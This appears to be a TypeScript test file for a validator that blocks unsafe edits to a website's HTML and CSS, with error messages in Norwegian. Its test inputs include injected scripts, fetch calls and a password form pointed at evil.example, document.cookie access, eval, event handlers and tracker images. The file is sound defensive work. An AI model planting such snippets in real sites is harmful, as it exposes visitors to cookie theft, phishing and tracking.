// Run: npm test  (Node 22.6+). Uses the real website files from the repo root.
import { readFileSync } from "node:fs";
import assert from "node:assert/strict";
import { test } from "node:test";
import { validateChange } from "../src/validate.ts";

const html = readFileSync(new URL("../../index.html", import.meta.url), "utf8");
const css = readFileSync(new URL("../../styles.css", import.meta.url), "utf8");

const ok = (path: string, before: string, after: string) => assert.deepEqual(validateChange(path, before, after), []);
const bad = (path: string, before: string, after: string, match: RegExp) => {
  const problems = validateChange(path, before, after);
  assert.ok(problems.some((p) => match.test(p)), `expected a problem matching ${match}, got ${JSON.stringify(problems)}`);
};
const replaceOnce = (s: string, a: string, b: string) => {
  assert.ok(s.includes(a), `fixture text not found: ${a}`);
  return s.replace(a, b);
};

test("unchanged files pass", () => {
  ok("index.html", html, html);
  ok("styles.css", css, css);
});

test("normal text edits pass, also inside the translations script", () => {
  let h = replaceOnce(html, "Entrepreneurs.", "Entrepreneurs and owners.");
  h = replaceOnce(h, "'hero.l1': 'Entrepreneurs.'", "'hero.l1': 'Entrepreneurs and owners.'");
  ok("index.html", html, h);
});

test("a new normal link to another website passes", () => {
  ok("index.html", html, replaceOnce(html, "</footer>", '<a href="https://example.org/">Example</a></footer>'));
});

test("CSS changes pass", () => {
  ok("styles.css", css, css + "\n.new-thing { color: #123456; }\n");
});

test("new scripts and code are blocked", () => {
  bad("index.html", html, replaceOnce(html, "</body>", "<script>alert(1)</script></body>"), /script/);
  bad("index.html", html, replaceOnce(html, "</body>", '<script src="https://evil.example/x.js"></script></body>'), /script|ekstern/);
  bad("index.html", html, replaceOnce(html, "const translations = {", "fetch('https://evil.example');const translations = {"), /nettverkskall/);
  bad("index.html", html, replaceOnce(html, "const translations = {", "document.cookie;const translations = {"), /cookies/);
  bad("index.html", html, replaceOnce(html, "const translations = {", "eval('1');const translations = {"), /eval/);
});

test("event handlers, iframes, forms and javascript: links are blocked", () => {
  bad("index.html", html, replaceOnce(html, "</footer>", '<span onclick="x()">x</span></footer>'), /hendelses/);
  bad("index.html", html, replaceOnce(html, "</footer>", '<img src="x" onmouseover="x()"></footer>'), /hendelses/);
  bad("index.html", html, replaceOnce(html, "</footer>", '<iframe src="https://evil.example"></iframe></footer>'), /iframe/);
  bad("index.html", html, replaceOnce(html, "</footer>", '<form action="https://evil.example"><input name="pw"></form></footer>'), /skjema/);
  bad("index.html", html, replaceOnce(html, "</footer>", '<a href="javascript:alert(1)">x</a></footer>'), /javascript/);
});

test("outside images and resources are blocked, links are not", () => {
  bad("index.html", html, replaceOnce(html, "</footer>", '<img src="https://tracker.example/p.gif"></footer>'), /ekstern/);
  bad("index.html", html, replaceOnce(html, "</head>", '<link rel="stylesheet" href="https://evil.example/x.css"></head>'), /link/);
  bad("styles.css", css, css + "\nbody { background: url(https://tracker.example/p.gif); }\n", /url/);
  bad("styles.css", css, css + '\n@import "https://evil.example/x.css";\n', /@import/);
});

test("broken files are blocked", () => {
  bad("index.html", html, html.replace("</body>", ""), /<\/body>/);
  bad("styles.css", css, css + "\n.x { color: red;\n", /krøll/);
});
